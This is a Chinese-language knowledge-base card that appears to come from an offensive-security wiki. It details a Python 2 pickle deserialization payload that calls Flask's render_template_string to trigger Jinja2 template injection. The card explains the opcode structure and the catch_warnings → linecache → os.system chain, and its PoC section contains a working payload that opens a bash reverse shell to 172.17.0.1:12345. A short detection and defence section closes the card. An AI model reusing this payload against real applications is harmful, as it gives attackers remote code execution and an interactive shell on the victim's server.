---
id: web-python-deserialization-pickle-flask-render-template-string-ssti
title: pickle 单条 GLOBAL 载荷直接调 flask.templating.render_template_string 变 SSTI：模板内嵌 __subclasses__ 循环找 catch_warnings，经 __repr__.im_func.func_globals.linecache.os.system 反弹 shell
type: scenario
domain: web
path: web/python/deserialization
technique: pickle-render-template-string-flask-ssti
tags:
- python
- python2
- pickle
- deserialization
- flask
- jinja2
- ssti
- opcode
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T08:53:18+08:00'
  notes: 已对照原文 0x05 节核对：协议 0 单载荷 cflask.templating\\nrender_template_string + S\"<Jinja 模板>\" + t R 的结构、模板内 ().__class__.__base__.__subclasses__() 按 __name__==catch_warnings 找类、经 x.__repr__.im_func.func_globals.linecache.os.system 执行反弹 shell 命令(末尾 &)与原文 payload 逐字符一致；im_func/func_globals 的 py2 语义与 warnings→linecache→os 引用链解释正确。无受影响版本表述，未设置。dedup 唯一 duplicate 为卡片自身，最相近的 pickle-reduce-render-template 卡为 render_template 渲染上传模板文件的不同链。未在本地复现。
url: /docs/web/python/deserialization/web-python-deserialization-pickle-flask-render-template-string-ssti/
draft: false
kb_aliases:
- pickle render_template_string
- flask.templating.render_template_string pickle
- pickle 转 SSTI
- pickle 直接 SSTI
- flask pickle SSTI payload
- catch_warnings linecache os.system
---

## 一句话结论

Flask 的 `render_template_string` 本身就是"渲染任意字符串模板"的 SSTI sink：pickle 协议 0 载荷只需一条 GLOBAL `flask.templating.render_template_string` + `S"<Jinja 模板>"` + REDUCE，就能把反序列化直接变成 SSTI；模板用 `{% for x in (().__class__.__base__.__subclasses__()) %}` 按 `__name__ == 'catch_warnings'` 找到类，再 `x.__repr__.im_func.func_globals.linecache.os.system('...')` 执行命令反弹 shell——全程一个载荷，无需上传模板文件。

## 原理

- `flask.templating.render_template_string(source)` 接收任意字符串当 Jinja2 模板渲染。只要目标环境装了 Flask 且 pickle 入口可被攻击者控制，pickle 的 GLOBAL 指令会自动 import `flask.templating`，REDUCE 直接调用该函数即可把攻击者给的模板字符串渲染成 SSTI。
- 原文载荷为协议 0 文本流：`c`（GLOBAL）取到 `flask.templating.render_template_string` 并 `p0` 记忆化 → `(` MARK → `S"<模板>"` 压入模板字符串并 `p1` → `t` 把栈上元素收成元组 `(template,)` 并 `p2` → `R` 以该元组调用 render_template_string 并 `p3` → `.` STOP。
- 模板里的 Jinja 表达式：`().__class__.__base__` 是 `object`，`. __subclasses__()` 枚举所有子类；`{%if x.__name__ =='catch_warnings'%}` 按类名定位 warnings 模块的 `catch_warnings`；然后 `x.__repr__.im_func.func_globals.linecache.os.system('<cmd>')`：
  - Python 2 中类属性 `__repr__` 是 unbound method，`.im_func` 是底层函数对象，`.func_globals` 是其 `__globals__` 字典（即 `warnings` 模块的 globals）；
  - `warnings` 模块导入了 `linecache`，`linecache` 又持有 `os` 模块引用，`linecache.os` 就是 os 模块，`.system('<cmd>')` 执行命令（原文命令末尾带 `&` 放后台）。
- 该模板沿用经典的"遍历 `__subclasses__` 按名字找类、不依赖下标"的 SSTI 路径，只是入口从请求参数换成了 pickle 反序列化。

## 触发条件

- 目标应用引入 Flask（`flask.templating` 可 import），且存在攻击者可控的 `pickle.loads`/`cPickle.loads` 入口。
- 目标运行在 Python 2（模板里用了 `im_func`、`func_globals` 两个 py2 属性；py3 需改为 `__globals__` 等写法）。
- 载荷走 pickle 协议 0（原文直接给出文本流字符串）。

## 利用步骤

1. 确认存在可控的 pickle 反序列化入口且应用运行 Flask（常见于 Flask session/cookie pickle、缓存、队列任务参数等）。
2. 构造协议 0 载荷：GLOBAL `flask.templating\nrender_template_string`，参数为一段包含 `__subclasses__` 循环的 Jinja 模板。
3. 模板中遍历 `().__class__.__base__.__subclasses__()`，匹配 `x.__name__ == 'catch_warnings'`，再经 `x.__repr__.im_func.func_globals.linecache.os.system('bash -c ... &')` 执行反弹 shell 命令。
4. `pickle.loads(payload)` 触发：GLOBAL 自动 import flask.templating，REDUCE 调 `render_template_string(模板)`，Jinja 渲染模板即执行命令。

## PoC

```python
# 原文载荷（协议 0 文本流，Python 2）
payload="cflask.templating\nrender_template_string\np0\n(S\"{% for x in (().__class__.__base__.__subclasses__()) %}{%if x.__name__ =='catch_warnings'%}{{x.__repr__.im_func.func_globals.linecache.os.system('bash -c \"bash -i >& /dev/tcp/172.17.0.1/12345 0>&1\" &')}}{%endif%}{%endfor %}\"\np1\ntp2\nRp3\n."
```

```text
# 载荷结构说明
c flask.templating        # GLOBAL
render_template_string
p0                        # 记忆化
(                         # MARK
S"{% for x in (().__class__.__base__.__subclasses__()) %}...{% endfor %}"   # 模板字符串
p1
t                         # TUPLE -> (template,)
p2
R                         # render_template_string(template)
p3
.                         # STOP
```

## 变体与关联

- 同族但构造不同：经 `pickle __reduce__` 调 `flask.render_template` 渲染上传目录里的模板文件（依赖 template_folder 与上传目录重合）见 [[web-python-deserialization-pickle-reduce-render-template-ssti]]；本条是单载荷内嵌模板直调 `render_template_string`，不需要文件上传。
- 模板侧 `__subclasses__` 按类名匹配 `catch_warnings` 的写法见 [[web-python-ssti-jinja2-subclass-loop-name-match-no-index]]；其它 Jinja2 子类链变体见 web/python/ssti 下相关卡（如 [[web-python-ssti-jinja2-subclasses-index-rce]]）。
- 同文其它 pickle 构造：py2 `input()`+`StringIO` 见 [[web-python-deserialization-pickle-py2-input-stringio-stdin-eval]]；`new.classobj` 伪装类见 [[web-python-deserialization-pickle-new-classobj-getinitargs-inst-call]]；`types.FunctionType`+`marshal.loads` 见 [[web-python-deserialization-pickle-marshal-functiontype-code-exec]]。
- 协议 0 opcode 语义对照见 [[web-python-deserialization-pker-opcode-primitives]]。

## 检测与防御

- 检测：pickle 载荷中出现 `flask.templating`、`render_template_string`、`render_template`、`__subclasses__`、`catch_warnings` 等字符串；对 `pickle.loads` 输入做 GLOBAL 白名单校验；WAF 侧对 base64/cookie 解码后的序列化数据做上述关键字与 `cflask` opcode 痕迹检查。
- 防御：不反序列化不可信数据；必须反序列化时用 `RestrictedUnpickler` 白名单（`flask` 模块不应在白名单内）；减少 Flask 模板渲染入口的可达面，避免把 render_template_string 用于任何拼接了不可信输入的路径。
